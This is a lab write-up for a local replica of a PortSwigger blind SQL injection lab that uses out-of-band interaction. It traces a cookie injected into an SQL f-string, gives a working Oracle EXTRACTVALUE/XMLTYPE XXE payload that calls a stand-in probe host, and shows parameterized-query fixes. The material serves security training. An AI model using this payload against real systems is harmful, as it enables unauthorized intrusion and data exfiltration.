# Blind SQL injection with out-of-band interaction

## 1. Origin and objective

The [PortSwigger lab](https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band) uses an analytics query whose result, error, and execution time do not affect the response. The objective is to cause a DNS interaction with Burp Collaborator. This local version records the equivalent interaction at `/interactions.php` and marks the lab solved after a valid callback.

The local collector **models** the database-side DNS effect; it does not make a real DNS request or require Burp Collaborator.

## 2. Build and access

From this lab directory: 

```powershell
docker compose up --build -d
```

Open `http://localhost:8502`. The interaction log is `http://localhost:8502/interactions.php`. Use `docker compose down` from this directory to stop this lab.

## 3. Source analysis and root cause

### 3.1. Trace the untrusted cookie

| Stage | Code in [`app.py`](app/app.py) | Meaning |
| --- | --- | --- |
| Source | `request.cookies.get("TrackingId", "demo")` | The attacker edits the analytics cookie. |
| Transformation | `unquote_plus(...)` and SQL f-string | Encoded cookie bytes become SQL syntax. |
| Simulated OOB sink | `EXTRACTVALUE`/`XMLTYPE` check, domain extraction, `record_interaction()` | The local adapter records the host the injected expression would resolve. |
| Observable result | `INTERACTIONS.append(...)` | The attacker sees a DNS-style event separately from the original response. |

```python
tracking = unquote_plus(request.cookies.get("TrackingId", "demo"))
query = f"SELECT tracking_id FROM analytics WHERE tracking_id = '{tracking}'"
if "EXTRACTVALUE" in query.upper() and "XMLTYPE" in query.upper():
    asyncio.create_task(record_interaction())
```

The f-string is the SQL construction boundary. In a real Oracle-backed application, injected `EXTRACTVALUE(xmltype(...))` can cause XML external-entity resolution, producing an external interaction. This local implementation recognizes that expression and schedules the collector event. `visit()` returns the ordinary page immediately, so the response is not a result oracle.

### 3.2. Data flow

```mermaid
flowchart TD
    A["Attacker controls TrackingId"] --> B["Decode cookie"]
    B --> C["Build analytics SQL"]
    C --> D["Recognize EXTRACTVALUE and XMLTYPE"]
    D --> E["Schedule OOB interaction"]
    E --> F["Collector stores hostname"]
    C --> G["Ordinary HTTP response"]
    F --> H["Attacker views interactions.php"]
```

Root cause: an untrusted cookie is inserted into an executable SQL expression, and database-side functionality can reach an external name. Async execution hides the symptom from the original HTTP response but does not remove the injection.

## 4. Reproduce step by step

### Step 1 — Establish the blind baseline

Capture `GET /` with `TrackingId=demo` in Burp Repeater. Change the cookie to an invalid value and compare responses. The page body gives no SQL result, and timing is not a useful signal in this lab.

### Step 2 — Build an OOB probe

Use an Oracle-style expression with your own unique hostname:

```http
TrackingId=x' UNION SELECT EXTRACTVALUE(xmltype('<!DOCTYPE root [<!ENTITY % remote SYSTEM "http://probe.oob-test.local/">%remote;]>'),'/l') FROM dual--
```

The quote closes the analytics string. `UNION SELECT` introduces a database expression. `xmltype` parses the XML, and `EXTRACTVALUE` causes evaluation; the parameter entity references the URL. `--` comments out the original suffix. In Burp, URL-encode the cookie value where required.

### Step 3 — Observe the separate interaction

Send the request, then open `/interactions.php`. A `DNS lookup` entry containing `probe.oob-test.local` is the evidence. The local collector records it after a short asynchronous delay. In the official lab, insert a Burp Collaborator hostname and poll the Collaborator tab.

This step proves reachability and injection. A fixed probe hostname does **not** by itself prove that secret data was exfiltrated; the next SQL OOB lab covers that.

## 5. Safe code and comparison

```python
# Vulnerable query construction
query = f"SELECT tracking_id FROM analytics WHERE tracking_id = '{tracking}'"

# Safe database binding
db.execute(
    "SELECT tracking_id FROM analytics WHERE tracking_id = %s",
    (tracking,),
)
```

Binding keeps `TrackingId` as data. Restrict database network egress and unnecessary XML/network functions as additional containment. Blocking only the hostname or hiding query errors does not repair the trust boundary.

## 6. Conclusion

The attacker receives an ordinary response but observes a DNS-style side effect. The important boundary is the cookie-to-SQL construction in `visit()`; async execution changes only how the flaw is detected.
